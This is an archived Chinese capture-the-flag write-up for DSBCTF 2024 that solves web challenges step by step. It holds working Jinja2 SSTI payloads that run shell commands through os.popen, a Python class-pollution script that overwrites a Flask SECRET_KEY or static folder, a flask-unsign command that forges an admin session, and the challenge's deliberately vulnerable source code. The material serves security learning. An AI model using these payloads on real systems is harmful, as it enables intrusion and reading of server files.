---
title: DSBCTF单身杯2024
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2025/11/28/DSBCTF-%E5%8D%95%E8%BA%AB%E6%9D%AF2024
published_at: '2025-11-28'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 小考点：数字123和字符串123的md5是一样的，但是强比较不一样 ssti有长度限制 利用config是字典的子类，我们可以使用update方法将我们要写的payload给储存到config里面，然后再取出来 目标： exp：
  拿到flag 注册进去 提示说利用注册去进行原型链污染，而且提到了身份，我们看看cooki...
license: 版权归原作者所有
content_hash: sha256:b0d0194d363ae2e2e911100a9423c38cc228cf3246f8a11db5b3a30ef51e3838
---

> **原文标题**：DSBCTF单身杯2024
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2025/11/28/DSBCTF-%E5%8D%95%E8%BA%AB%E6%9D%AF2024>
> **发布日期**：2025-11-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 签到·好玩的PHP

小考点：数字123和字符串123的md5是一样的，但是强比较不一样

## ezzz_ssti

ssti有长度限制

利用`config`是字典的子类，我们可以使用update方法将我们要写的payload给储存到config里面，然后再取出来

目标：

```tex
{{lipsum.__globals__.os.popen('cat /f*').read()}}
```

exp：

```tex
{%set x=config.update(a=lipsum.__globals__)%}#长度太长了
可以先把config.update给存一下
{%set x=config.update(a=config.update)%}
{%set x=config.a(b=lipsum.__globals__)%}
{{config.b.os.popen('cat /f*').read()}}
```

拿到flag

## ez_inject

注册进去

![image-20251129185509255](./images/01.webp)

![image-20251129185541908](./images/02.webp)

提示说利用注册去进行原型链污染，而且提到了身份，我们看看cookie

```tex
.eJwdzUsKhDAQANGrhF4biPmM4lmE0GpnzCIJpBUR8e46U4u3rQtoXotPxIxfggHOsleBmQ-qIrL4147bvAVey3GpT6fIYC9t6PBlWmRvrZKatDPBOQra3GOGBiJ7XFLMMKgGdqaaMf0GrTZwP_zzJOE.aSrQ5w.ktXLaj3P75GzmyN1QiItSA52NcI
```

这里是session，大抵就是flask的session伪造了，密钥提示我们去污染`app.config.SECRET_KEY`

```python
import requests
url = "http://2ee11bb0-05f6-4dda-865c-21b1c010b233.challenge.ctf.show/register"
payload = {
    "username":"1",
    "password":"1",
    "__init__":{
        "__globals__":{
            "app":{
                "config":{"SECRET_KEY":"rufeii"}
            }
        }
    }
}
res = requests.post(url,json=payload)
print(res.text)
```

然后就是伪造session

```tex
flask-unsign --sign --cookie "{'is_admin': 1, 'username': '1'}" --secret 'rufeii'
```

![image-20251129191712309](./images/03.webp)

之后就是ssti不需要`{{}}`，应该就过滤了点关键字很好打

```tex
cycler['__in''it__']['__glo''bals__'].os.popen('ls /').read()
cycler['__in''it__']['__glo''bals__'].os.popen('nl /f*').read()
```

### 非预期

污染的时候直接尝试污染静态目录

```python
import requests

url = "http://3b889b74-472b-4490-8994-17e02fe934b1.challenge.ctf.show/register"

payload={
    "username": "test",
    "password": "test",
    "__init__": {
        "__globals__": {
            "app": {
                "_static_folder":"/"
            }
        }
    }
}

r = requests.post(url=url, json=payload)

print(r.text)
```

最后我把源码拿了一下/var/www/html/app.py

```python
from flask import Flask, abort, session, request, redirect, url_for, render_template, render_template_string, jsonify
from utils import waf, key

app = Flask(__name__)

# 设置SECRET_KEY
app.config['SECRET_KEY'] = 'ctfshow5201314'
app.config['SESSION_COOKIE_NAME'] = 'user'

users = {}

valid_urls = ['/logout', '/', '/echo', '/secret', '/register', '/login', '/chat']

class CTFer:
    def __init__(self, username, password):
        self.username = username
        self.password = password
        self.is_admin = 0  # 也可以设置默认的 is_admin

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and isinstance(v, dict):
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and isinstance(v, dict):
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

# 装饰器用于验证 URL
def require_valid_url(f):
    def wrapper(*args, **kwargs):
        if request.path not in valid_urls:
            return jsonify({"status": "fail", "message": "Access denied"}), 403
        return f(*args, **kwargs)

    wrapper.__name__ = f.__name__  # 保持视图函数名称
    return wrapper

@app.route('/')
@require_valid_url
def index():
    if 'username' in session:
        return render_template('index.html', username=session['username'], echo_message=session.get('echo_message'))
    return render_template('index.html', echo_message=session.get('echo_message'))

@app.route('/register', methods=['GET', 'POST'])
@require_valid_url
def register():
    if request.method == 'POST':
        if request.is_json:  # 处理 JSON 请求
            username = request.json.get('username')
            password = request.json.get('password')

            if username in users:
                return jsonify({"status": "fail", "message": "Username already exists"}), 400

            ctfer = CTFer(username, password)
            merge(request.json, ctfer)
            users[ctfer.username] = {'password': ctfer.password, 'is_admin': ctfer.is_admin}
            return jsonify({"status": "success", "message": "Yeah~ You succeeded!"})

        # 处理表单请求
        data = request.form.to_dict(flat=False)
        username = data.get('username', [''])[0]
        password = data.get('password', [''])[0]

        if username in users:
            return 'Username already exists', 400

        users[username] = {'password': password, 'is_admin': 0}
        return redirect(url_for('login'))

    return render_template('register.html')

@app.route('/login', methods=['GET', 'POST'])
@require_valid_url
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')

        if username in users and users[username]['password'] == password:
            session['username'] = username
            session['is_admin'] = users[username]['is_admin']
            return redirect(url_for('index'))
        else:
            return 'Invalid credentials'

    return render_template('login.html')

@app.route('/logout')
@require_valid_url
def logout():
    session.pop('username', None)
    session.pop('is_admin', None)
    return redirect(url_for('index'))

@app.route('/chat')
@require_valid_url
def chat():
    return render_template('chat.html')

@app.route('/secret')
@require_valid_url
def secret():
    if 'is_admin' in session and session['is_admin'] == 1:
        with open('secret.txt', 'r') as file:
            secret_content = file.read()
        return render_template('secret.html', secret_content=secret_content)
    else:
        return render_template('access_denied.html'), 403

@app.route('/echo', methods=['POST'])
@require_valid_url
def echo():
    message = request.form.get('message')
    session['echo_message'] = message
    if 'is_admin' in session and session['is_admin'] == 1:
        if key(message):
            if waf(message):
                template = 'your answer is {{%s}}' % session['echo_message']

                try:
                    render_template_string(template)
                    session['echo_message'] = render_template_string(template)
                except:
                    abort(404)
            return redirect(url_for('index'))
        else:
            session['echo_message'] = 'You can bypass it!'
            return redirect(url_for('index'))
    else:
        return redirect(url_for('index'))

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=5000)
```

## 迷雾重重

php的题目不是训练的重点，不想写
